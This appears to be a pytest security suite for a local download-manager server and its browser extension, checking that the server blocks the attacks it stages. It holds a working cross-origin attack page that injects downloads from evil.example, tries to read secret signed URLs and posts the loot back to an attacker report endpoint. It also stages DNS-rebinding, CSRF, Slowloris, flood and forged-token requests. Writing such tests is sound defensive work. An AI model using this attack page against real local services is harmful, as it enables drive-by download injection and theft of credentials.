"""S3c Item (2) RED->GREEN Security & Browser Attack Suite.

Tests real attack vectors against:
1. Real headless Google Chrome, Brave, and Microsoft Edge executing cross-origin webpage `fetch()` attacks
2. Loopback server CORS/PNA removal, Host (DNS rebinding), Origin, Content-Type (CSRF), 64 KB body cap, malformatted JSON, removed /api/settings
3. Per-install HMAC `X-JPD-Token` enforcement on `/api/download` & `/api/status`, plus query/userinfo/path stripping on `/api/status`
4. `ThreadingHTTPServer` stall isolation (Slowloris client does not block concurrent client) + rate limiting (`429`)
5. Single-source extension ID allowlist (fixed RSA `"key"` ID + Gecko ID, zero Tonec/legacy IDs, Firefox dynamic `moz-extension://*` gated strictly by Firefox token)
6. Native Messaging `1 MB` frame cap & caller extension ID allowlist enforcement in `broker.py`, `host_app.py`, and `main_app.py`
7. Parent-process browser image identification (including intermediate `cmd.exe` launcher hops) & live per-browser Settings chip enforcement in both Host and Server
"""

from __future__ import annotations

from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import io
import json
import os
import socket
import struct
import subprocess
import sys
import tempfile
import threading
import time
from typing import Any

import pytest
import requests

from jpd_broker.broker import NativeMessageBroker
from jpd_gui.settings import settings
from jpd_scheduler.queue import DownloadQueue
from jpd_server.server import LocalDownloadServer

REPO_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
EXPECTED_CHROMIUM_EXT_ID = "kajaphghkilckiohejdgmogjkhamomnb"
EXPECTED_FIREFOX_GECKO_ID = "{da5f5b5d-c2c8-4bdb-b553-eaaf87f1608b}"
TONEC_CHROMIUM_ID = "ngpampappnmepgilojfohadhhmbhlaek"
TONEC_FIREFOX_ID = "mozilla_cc3@internetdownloadmanager.com"

INSTALLED_CHROMIUM_BROWSERS: tuple[tuple[str, str], ...] = (
    ("chrome", r"C:\Program Files\Google\Chrome\Application\chrome.exe"),
    ("brave", r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe"),
    ("edge", r"C:\Program Files (x86)\Microsoft\Edge\Application\msedge.exe"),
)


@pytest.mark.timeout(90)
def _terminate_browser_tree_win32(proc: subprocess.Popen, wait_s: float = 5.0) -> None:
    """Terminates a Chromium/Edge process AND all spawned child processes (GPU/Network/Crashpad) cleanly."""
    if proc is None:
        return
    if sys.platform == "win32":
        try:
            subprocess.run(
                ["taskkill", "/F", "/T", "/PID", str(proc.pid)],
                stdout=subprocess.DEVNULL,
                stderr=subprocess.DEVNULL,
                timeout=5,
            )
        except Exception:
            pass
    else:
        try:
            proc.terminate()
        except Exception:
            pass
    try:
        proc.wait(timeout=wait_s)
    except Exception:
        try:
            proc.kill()
            proc.wait(timeout=2.0)
        except Exception:
            pass
    # Wait briefly for Windows kernel to release async NTFS/cache handles of terminated child processes
    if sys.platform == "win32":
        time.sleep(0.35)


@pytest.mark.local_only
def test_s3c2_attack1_real_headless_chrome_brave_edge_cross_origin_webpage_blocked(tmp_path):
    """Real headless Chrome, Brave, and Edge loading an evil cross-origin page MUST fail to queue downloads or read /api/status."""
    dl_dir = tmp_path / "VictimDownloads"
    dl_dir.mkdir()
    for cat in ("Umum", "Video", "Musik", "Gambar", "Program", "Dokumen", "Berkas Terkompresi"):
        settings.set_category_path(cat, str(dl_dir))

    victim_queue = DownloadQueue()
    seeded_id = victim_queue.add_task(
        url="https://storage.example.com/backup.7z?AWSAccessKeyId=AKIAIOSFODNN7&Signature=TOPSECRET_SIG_9911",
        output_path=str(dl_dir / "backup.7z"),
    )
    ipc_server = LocalDownloadServer(host="127.0.0.1", port=0, queue=victim_queue)
    ipc_server.start()
    ipc_port = ipc_server.port

    reports: dict[str, dict[str, Any]] = {}
    report_ev = threading.Event()

    class _EvilPageHandler(BaseHTTPRequestHandler):
        def log_message(self, fmt: str, *args: Any) -> None:
            pass

        def do_GET(self) -> None:
            if self.path.startswith("/attack.html"):
                html = f"""<!doctype html>
<html><body><script>
(async () => {{
  const params = new URLSearchParams(location.search);
  const bname = params.get('b') || 'unknown';
  const targetBase = 'http://127.0.0.1:{ipc_port}';
  const out = {{ browser: bname, ua: navigator.userAgent, post_json_ok: false, post_text_ok: false, status_leak_ok: false, leaked_body: '' }};

  try {{
    const r1 = await fetch(targetBase + '/api/download', {{
      method: 'POST',
      headers: {{ 'Content-Type': 'application/json' }},
      body: JSON.stringify({{ url: 'https://evil.example/driveby_' + bname + '.zip', title: 'driveby_' + bname + '.zip' }})
    }});
    if (r1.ok) out.post_json_ok = true;
  }} catch (e) {{}}

  try {{
    const r2 = await fetch(targetBase + '/api/download', {{
      method: 'POST',
      headers: {{ 'Content-Type': 'text/plain' }},
      body: JSON.stringify({{ url: 'https://evil.example/csrf_' + bname + '.zip', title: 'csrf_' + bname + '.zip' }})
    }});
    if (r2.ok) out.post_text_ok = true;
  }} catch (e) {{}}

  try {{
    const r3 = await fetch(targetBase + '/api/status?taskId={seeded_id}');
    if (r3.ok) {{
      const txt = await r3.text();
      out.status_leak_ok = true;
      out.leaked_body = txt;
    }}
  }} catch (e) {{}}

  await fetch('/report', {{
    method: 'POST',
    headers: {{ 'Content-Type': 'application/json' }},
    body: JSON.stringify(out)
  }});
}})();
</script></body></html>""".encode("utf-8")
                self.send_response(200)
                self.send_header("Content-Type", "text/html; charset=utf-8")
                self.send_header("Content-Length", str(len(html)))
                self.end_headers()
                self.wfile.write(html)
                return
            self.send_response(404)
            self.end_headers()

        def do_POST(self) -> None:
            if self.path == "/report":
                n = int(self.headers.get("Content-Length", "0"))
                data = json.loads(self.rfile.read(n).decode("utf-8"))
                reports[data["browser"]] = data
                self.send_response(200)
                self.end_headers()
                report_ev.set()
                return
            self.send_response(404)
            self.end_headers()

    evil_srv = ThreadingHTTPServer(("127.0.0.1", 0), _EvilPageHandler)
    threading.Thread(target=evil_srv.serve_forever, daemon=True).start()
    evil_port = evil_srv.server_address[1]

    try:
        for bname, exe_path in INSTALLED_CHROMIUM_BROWSERS:
            assert os.path.isfile(exe_path), f"Expected installed browser at {exe_path}"
            report_ev.clear()
            # Use `http://localhost:<evil_port>` so the browser origin (`http://localhost:<evil_port>`)
            # is strictly cross-origin relative to `http://127.0.0.1:<ipc_port>`!
            attack_url = f"http://localhost:{evil_port}/attack.html?b={bname}"
            with tempfile.TemporaryDirectory(prefix=f"jpd_hl_{bname}_") as ud:
                proc = subprocess.Popen(
                    [
                        exe_path,
                        "--headless=new",
                        "--disable-gpu",
                        "--disable-background-networking",
                        "--disk-cache-size=1",
                        "--media-cache-size=1",
                        "--no-first-run",
                        "--no-default-browser-check",
                        f"--user-data-dir={ud}",
                        attack_url,
                    ],
                    stdout=subprocess.DEVNULL,
                    stderr=subprocess.DEVNULL,
                )
                try:
                    assert report_ev.wait(timeout=20.0), f"Headless {bname} did not execute attack page in time"
                finally:
                    _terminate_browser_tree_win32(proc)

        for bname, _ in INSTALLED_CHROMIUM_BROWSERS:
            rep = reports[bname]
            assert rep["post_json_ok"] is False, f"Headless {bname} succeeded in cross-origin JSON POST /api/download!"
            assert rep["post_text_ok"] is False, f"Headless {bname} succeeded in text/plain CSRF POST /api/download!"
            assert rep["status_leak_ok"] is False, f"Headless {bname} read /api/status cross-origin: {rep['leaked_body']}"
            assert "TOPSECRET_SIG_9911" not in rep["leaked_body"]

        injected = [t for t in victim_queue.list_tasks() if t.task_id != seeded_id]
        assert injected == [], f"Cross-origin browser attack injected {len(injected)} task(s): {[t.url for t in injected]}"
    finally:
        evil_srv.shutdown()
        evil_srv.server_close()
        ipc_server.stop()


def test_s3c2_attack2_cors_pna_host_origin_content_type_and_body_limits(tmp_path):
    """Server must strip all CORS/PNA headers, reject OPTIONS, enforce Host/Origin/Content-Type/64KB cap, and remove /api/settings."""
    dl_dir = tmp_path / "Dl2"
    dl_dir.mkdir()
    for cat in ("Umum", "Video", "Musik", "Gambar", "Program", "Dokumen", "Berkas Terkompresi"):
        settings.set_category_path(cat, str(dl_dir))
    settings.set_language("id")

    q = DownloadQueue()
    srv = LocalDownloadServer(host="127.0.0.1", port=0, queue=q)
    srv.start()
    base = f"http://127.0.0.1:{srv.port}"
    try:
        # 1. Preflight OPTIONS with Private-Network-Access request -> 403, zero CORS/PNA headers
        r_opt = requests.options(
            f"{base}/api/download",
            headers={
                "Origin": "https://evil.example",
                "Access-Control-Request-Method": "POST",
                "Access-Control-Request-Private-Network": "true",
            },
            timeout=3,
        )
        assert r_opt.status_code == 403
        assert "Access-Control-Allow-Origin" not in r_opt.headers
        assert "Access-Control-Allow-Private-Network" not in r_opt.headers

        # 2. DNS Rebinding Host header -> 403
        r_host = requests.get(
            f"{base}/api/ping",
            headers={"Host": "evil.rebind.attacker"},
            timeout=3,
        )
        assert r_host.status_code == 403

        # 3. Web Origins -> ALWAYS 403 on all endpoints
        for bad_origin in ("https://evil.example", "http://127.0.0.1:8080", "null", "file://"):
            r_orig = requests.post(
                f"{base}/api/download",
                headers={"Origin": bad_origin, "Content-Type": "application/json"},
                data=json.dumps({"url": "https://example.com/a.zip"}),
                timeout=3,
            )
            assert r_orig.status_code == 403, f"Origin {bad_origin!r} was not rejected with 403 (got {r_orig.status_code})"

        # 4. Content-Type text/plain CSRF -> 415
        r_ct = requests.post(
            f"{base}/api/download",
            headers={"Content-Type": "text/plain"},
            data=json.dumps({"url": "https://example.com/csrf.zip"}),
            timeout=3,
        )
        assert r_ct.status_code == 415

        # 5. Oversized > 64 KB payload -> 413
        big_body = json.dumps({"url": "https://example.com/big.zip", "padding": "A" * 70000})
        r_big = requests.post(
            f"{base}/api/download",
            headers={"Content-Type": "application/json"},
            data=big_body,
            timeout=3,
        )
        assert r_big.status_code == 413

        # 6. Removed /api/settings endpoint -> 404, language unchanged
        r_set = requests.post(
            f"{base}/api/settings",
            headers={"Content-Type": "application/json"},
            data=json.dumps({"language": "en"}),
            timeout=3,
        )
        assert r_set.status_code == 404
        assert settings.get_language() == "id"
        assert q.list_tasks() == []
    finally:
        srv.stop()


def test_s3c2_attack3_token_required_and_status_strips_query_and_userinfo(tmp_path, monkeypatch):
    """/api/download and /api/status must enforce X-JPD-Token via compare_digest and sanitize leaked URLs/paths."""
    monkeypatch.setenv("LOCALAPPDATA", str(tmp_path))
    dl_dir = tmp_path / "Dl3"
    dl_dir.mkdir()
    for cat in ("Umum", "Video", "Musik", "Gambar", "Program", "Dokumen", "Berkas Terkompresi"):
        settings.set_category_path(cat, str(dl_dir))

    q = DownloadQueue()
    tid = q.add_task(
        url="https://alice:hunter2@files.example.org/priv/doc.pdf?X-Amz-Signature=SECRET123#page=2",
        output_path=str(dl_dir / "doc.pdf"),
    )
    task = q.get_task(tid)
    task.error = r"Failed writing C:\Users\Alice\Downloads\doc.pdf from https://files.example.org/priv/doc.pdf?X-Amz-Signature=SECRET123"

    srv = LocalDownloadServer(host="127.0.0.1", port=0, queue=q)
    srv.start()
    base = f"http://127.0.0.1:{srv.port}"
    try:
        # 1. Missing token -> 401 with extension update message
        r_no_tok = requests.post(
            f"{base}/api/download",
            headers={"Content-Type": "application/json"},
            json={"url": "https://example.com/unauth.zip"},
            timeout=3,
        )
        assert r_no_tok.status_code == 401
        assert "extension" in r_no_tok.text.lower()

        # 2. Forged token -> 401
        r_bad_tok = requests.post(
            f"{base}/api/download",
            headers={"Content-Type": "application/json", "X-JPD-Token": "v1.chrome.12345.forged_mac_value"},
            json={"url": "https://example.com/forged.zip"},
            timeout=3,
        )
        assert r_bad_tok.status_code == 401

        # 3. Unauthenticated /api/status -> 401 (does NOT leak SECRET123 or hunter2)
        r_stat_unauth = requests.get(f"{base}/api/status?taskId={tid}", timeout=3)
        assert r_stat_unauth.status_code == 401
        assert "SECRET123" not in r_stat_unauth.text
        assert "hunter2" not in r_stat_unauth.text

        # 4. /api/ping works unauthenticated with minimal info and zero CORS headers
        r_ping = requests.get(f"{base}/api/ping", timeout=3)
        assert r_ping.status_code == 200
        assert "Access-Control-Allow-Origin" not in r_ping.headers

        # 5. Authenticated /api/status strips query string, fragment, userinfo, and local paths!
        from jpd_core.browser_ident import issue_ipc_token

        tok = issue_ipc_token("chrome")
        r_stat_ok = requests.get(
            f"{base}/api/status?taskId={tid}",
            headers={
                "X-JPD-Token": tok,
                "Origin": f"chrome-extension://{EXPECTED_CHROMIUM_EXT_ID}",
            },
            timeout=3,
        )
        assert r_stat_ok.status_code == 200
        sbody = r_stat_ok.json()
        assert sbody["task"]["url"] == "https://files.example.org/priv/doc.pdf"
        assert "SECRET123" not in r_stat_ok.text
        assert "hunter2" not in r_stat_ok.text
        assert r"C:\Users\Alice" not in r_stat_ok.text
    finally:
        srv.stop()


def test_s3c2_attack4_rate_limiting_and_threading_concurrency_timeout(tmp_path):
    """Stalled Slowloris socket must NOT block concurrent requests (ThreadingHTTPServer), and flood must hit 429."""
    q = DownloadQueue()
    srv = LocalDownloadServer(host="127.0.0.1", port=0, queue=q)
    srv.start()
    base = f"http://127.0.0.1:{srv.port}"
    slow_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    try:
        # Open raw connection and send incomplete HTTP request line (stalls handler waiting for CRLF)
        slow_sock.connect(("127.0.0.1", srv.port))
        slow_sock.sendall(b"POST /api/download HTTP/1.1\r\nHost: 127.0.0.1\r\n")

        # Concurrent ping MUST still respond quickly (< 1.5s) because server is multi-threaded!
        t0 = time.monotonic()
        r_fast = requests.get(f"{base}/api/ping", timeout=1.5)
        elapsed = time.monotonic() - t0
        assert r_fast.status_code == 200
        assert elapsed < 1.5

        # Flood 50 rapid requests -> must trigger 429 rate limit
        statuses = [requests.get(f"{base}/api/ping", timeout=2).status_code for _ in range(50)]
        assert 429 in statuses, f"Expected 429 rate limit during burst flood, got {set(statuses)}"
    finally:
        try:
            slow_sock.close()
        except Exception:
            pass
        srv.stop()


def test_s3c2_attack5_single_source_allowlist_and_manifest_hygiene(tmp_path, monkeypatch):
    """Single-source allowlist removes Tonec/legacy IDs and enforces Chromium allowlist + Firefox token-only origin."""
    monkeypatch.setenv("LOCALAPPDATA", str(tmp_path))
    dl_dir = tmp_path / "Dl5"
    dl_dir.mkdir()
    for cat in ("Umum", "Video", "Musik", "Gambar", "Program", "Dokumen", "Berkas Terkompresi"):
        settings.set_category_path(cat, str(dl_dir))

    from scripts.register_extension import generate_native_host_manifests

    fake_host = tmp_path / "JustPressDownloadHost.exe"
    fake_host.write_bytes(b"MZ-stub")
    chrom_m_path, moz_m_path = generate_native_host_manifests(str(tmp_path / "manifests"), str(fake_host))
    chrom_manifest = json.load(open(chrom_m_path, encoding="utf-8"))
    moz_manifest = json.load(open(moz_m_path, encoding="utf-8"))
    ext_manifest = json.load(open(os.path.join(REPO_ROOT, "extension", "manifest.json"), encoding="utf-8"))

    # 1. Verify zero Tonec or legacy placeholder/path-hash IDs in host manifests
    origins_joined = " ".join(chrom_manifest.get("allowed_origins", []))
    assert TONEC_CHROMIUM_ID not in origins_joined, "Tonec IDM CWS ID still in Chromium host manifest!"
    assert "idmcloneextensionid" not in origins_joined
    assert "pbhnaclienkiinppjnpfdhohagnpkjoj" not in origins_joined
    assert f"chrome-extension://{EXPECTED_CHROMIUM_EXT_ID}/" in chrom_manifest["allowed_origins"]

    moz_exts = moz_manifest.get("allowed_extensions", [])
    assert TONEC_FIREFOX_ID not in moz_exts, "Tonec IDM Firefox ID still in Mozilla host manifest!"
    assert "idmclone@extensions.org" not in moz_exts
    assert moz_exts == [EXPECTED_FIREFOX_GECKO_ID]

    # 2. Verify extension/manifest.json carries matching RSA `key`
    assert "key" in ext_manifest and len(ext_manifest["key"]) > 200

    # 3. Server origin + token cross-validation (Chromium allowlist vs Firefox random UUID + token)
    from jpd_core.browser_ident import issue_ipc_token

    chrome_tok = issue_ipc_token("chrome")
    firefox_tok = issue_ipc_token("firefox")

    q = DownloadQueue()
    srv = LocalDownloadServer(host="127.0.0.1", port=0, queue=q)
    srv.start()
    base = f"http://127.0.0.1:{srv.port}"
    try:
        # Foreign chrome-extension ID rejected with 403 EVEN WITH valid token!
        r_foreign = requests.post(
            f"{base}/api/download",
            headers={
                "Origin": f"chrome-extension://{TONEC_CHROMIUM_ID}",
                "X-JPD-Token": chrome_tok,
                "Content-Type": "application/json",
            },
            json={"url": "https://example.com/f1.zip"},
            timeout=3,
        )
        assert r_foreign.status_code == 403

        # Allowlisted chrome-extension ID + Chrome token -> 200
        r_chrom_ok = requests.post(
            f"{base}/api/download",
            headers={
                "Origin": f"chrome-extension://{EXPECTED_CHROMIUM_EXT_ID}",
                "X-JPD-Token": chrome_tok,
                "Content-Type": "application/json",
            },
            json={"url": "https://example.com/c_ok.zip"},
            timeout=3,
        )
        assert r_chrom_ok.status_code == 200

        # Random per-install moz-extension UUID without token -> 401; with Chrome token -> 403; with Firefox token -> 200!
        moz_origin = "moz-extension://9f8e7d6c-5b4a-4321-8765-abcdef012345"
        r_moz_notok = requests.post(
            f"{base}/api/download",
            headers={"Origin": moz_origin, "Content-Type": "application/json"},
            json={"url": "https://example.com/m_no.zip"},
            timeout=3,
        )
        assert r_moz_notok.status_code == 401

        r_moz_wrong_tok = requests.post(
            f"{base}/api/download",
            headers={"Origin": moz_origin, "X-JPD-Token": chrome_tok, "Content-Type": "application/json"},
            json={"url": "https://example.com/m_wrong.zip"},
            timeout=3,
        )
        assert r_moz_wrong_tok.status_code == 403

        r_moz_ok = requests.post(
            f"{base}/api/download",
            headers={"Origin": moz_origin, "X-JPD-Token": firefox_tok, "Content-Type": "application/json"},
            json={"url": "https://example.com/m_ok.zip"},
            timeout=3,
        )
        assert r_moz_ok.status_code == 200
    finally:
        srv.stop()


def test_s3c2_attack6_native_messaging_1mb_cap_and_caller_allowlist(tmp_path):
    """Native Messaging must enforce <= 1 MB message size and reject unallowlisted extension callers."""
    # 1. > 1 MB header in NativeMessageBroker.read_message must raise ValueError immediately without reading 2 MB
    broker = NativeMessageBroker()
    oversized_stream = io.BytesIO(struct.pack("<I", 2_000_000) + b"{}")
    with pytest.raises(ValueError, match="1048576|1 MB|too large"):
        broker.read_message(oversized_stream)

    # 2. Subprocess invocation of host_app.py with Tonec / foreign extension ID must be rejected
    env = dict(os.environ)
    env["LOCALAPPDATA"] = str(tmp_path)
    req_bytes = json.dumps({"action": "get_token"}).encode("utf-8")
    framed = struct.pack("<I", len(req_bytes)) + req_bytes

    proc_bad = subprocess.run(
        [sys.executable, os.path.join(REPO_ROOT, "host_app.py"), f"chrome-extension://{TONEC_CHROMIUM_ID}/"],
        input=framed,
        capture_output=True,
        env=env,
        timeout=10,
    )
    assert len(proc_bad.stdout) >= 4
    n_bad = struct.unpack("<I", proc_bad.stdout[:4])[0]
    resp_bad = json.loads(proc_bad.stdout[4 : 4 + n_bad].decode("utf-8"))
    assert resp_bad.get("status") == "error"
    assert "token" not in resp_bad

    # 3. Subprocess invocation of host_app.py with our allowlisted Chromium ID returns valid token
    proc_ok = subprocess.run(
        [sys.executable, os.path.join(REPO_ROOT, "host_app.py"), f"chrome-extension://{EXPECTED_CHROMIUM_EXT_ID}/"],
        input=framed,
        capture_output=True,
        env=env,
        timeout=10,
    )
    assert len(proc_ok.stdout) >= 4
    n_ok = struct.unpack("<I", proc_ok.stdout[:4])[0]
    resp_ok = json.loads(proc_ok.stdout[4 : 4 + n_ok].decode("utf-8"))
    assert resp_ok.get("status") == "ok"
    assert isinstance(resp_ok.get("token"), str) and resp_ok["token"].startswith("v1.")


def test_s3c2_attack7_parent_process_browser_identification_and_per_browser_chip_enforcement(tmp_path, monkeypatch):
    """Parent process image maps browsers (even across cmd.exe launcher hops) and enforces Settings chips in BOTH Host and Server."""
    monkeypatch.setenv("LOCALAPPDATA", str(tmp_path))
    dl_dir = tmp_path / "Dl7"
    dl_dir.mkdir()
    for cat in ("Umum", "Video", "Musik", "Gambar", "Program", "Dokumen", "Berkas Terkompresi"):
        settings.set_category_path(cat, str(dl_dir))

    from jpd_core.browser_ident import classify_process_chain, issue_ipc_token

    # 1. Process-chain classification (direct + launcher hop + fallback)
    assert classify_process_chain([r"C:\Program Files\BraveSoftware\Brave-Browser\Application\brave.exe"]) == "brave"
    assert classify_process_chain([r"C:\Windows\System32\cmd.exe", r"C:\Users\Alice\AppData\Local\Programs\Opera\opera.exe"]) == "opera"
    assert classify_process_chain([r"C:\Windows\System32\conhost.exe", r"C:\Program Files\Vivaldi\Application\vivaldi.exe"]) == "other_chromium"
    assert classify_process_chain([r"C:\Program Files\WindowsApps\TheBrowserCompany.Arc\Arc.exe"]) == "other_chromium"
    assert classify_process_chain([r"C:\Program Files\Mozilla Firefox\firefox.exe"]) == "firefox"
    assert classify_process_chain([r"C:\CustomLauncher\wrapper.exe"]) == "unknown"

    # 2. Issue tokens while Chrome & Brave are both enabled, then disable Chrome ONLY (Brave shares Chrome registry key!)
    tok_chrome = issue_ipc_token("chrome")
    tok_brave = issue_ipc_token("brave")
    tok_other = issue_ipc_token("other_chromium")
    tok_unknown = issue_ipc_token("unknown")

    settings.data["browser_integration"] = {
        "chrome": False,
        "edge": True,
        "firefox": True,
        "opera": False,
        "brave": True,
        "other_chromium": False,
    }
    settings._save()

    # 3. Native broker / host refuses token & download for disabled `chrome` while allowing `brave`!
    broker = NativeMessageBroker()
    res_host_chrome = broker.handle_command(
        {"action": "get_token"},
        caller_origin=f"chrome-extension://{EXPECTED_CHROMIUM_EXT_ID}/",
        caller_browser="chrome",
    )
    assert res_host_chrome["status"] == "error" and "disabled" in res_host_chrome["error"].lower()

    res_host_brave = broker.handle_command(
        {"action": "get_token"},
        caller_origin=f"chrome-extension://{EXPECTED_CHROMIUM_EXT_ID}/",
        caller_browser="brave",
    )
    assert res_host_brave["status"] == "ok" and res_host_brave["token"].startswith("v1.brave.")

    # 4. Server ALSO rejects already-cached `tok_chrome` and `tok_other` with 403 while accepting `tok_brave` and `tok_unknown`!
    q = DownloadQueue()
    srv = LocalDownloadServer(host="127.0.0.1", port=0, queue=q)
    srv.start()
    base = f"http://127.0.0.1:{srv.port}"
    ext_origin = f"chrome-extension://{EXPECTED_CHROMIUM_EXT_ID}"
    try:
        r_c = requests.post(
            f"{base}/api/download",
            headers={"Origin": ext_origin, "X-JPD-Token": tok_chrome, "Content-Type": "application/json"},
            json={"url": "https://example.com/from_disabled_chrome.zip"},
            timeout=3,
        )
        assert r_c.status_code == 403

        r_o = requests.post(
            f"{base}/api/download",
            headers={"Origin": ext_origin, "X-JPD-Token": tok_other, "Content-Type": "application/json"},
            json={"url": "https://example.com/from_disabled_vivaldi.zip"},
            timeout=3,
        )
        assert r_o.status_code == 403

        r_b = requests.post(
            f"{base}/api/download",
            headers={"Origin": ext_origin, "X-JPD-Token": tok_brave, "Content-Type": "application/json"},
            json={"url": "https://example.com/from_enabled_brave.zip"},
            timeout=3,
        )
        assert r_b.status_code == 200

        r_u = requests.post(
            f"{base}/api/download",
            headers={"Origin": ext_origin, "X-JPD-Token": tok_unknown, "Content-Type": "application/json"},
            json={"url": "https://example.com/from_unknown_parent.zip"},
            timeout=3,
        )
        assert r_u.status_code == 200
        assert len(q.list_tasks()) == 2
    finally:
        srv.stop()
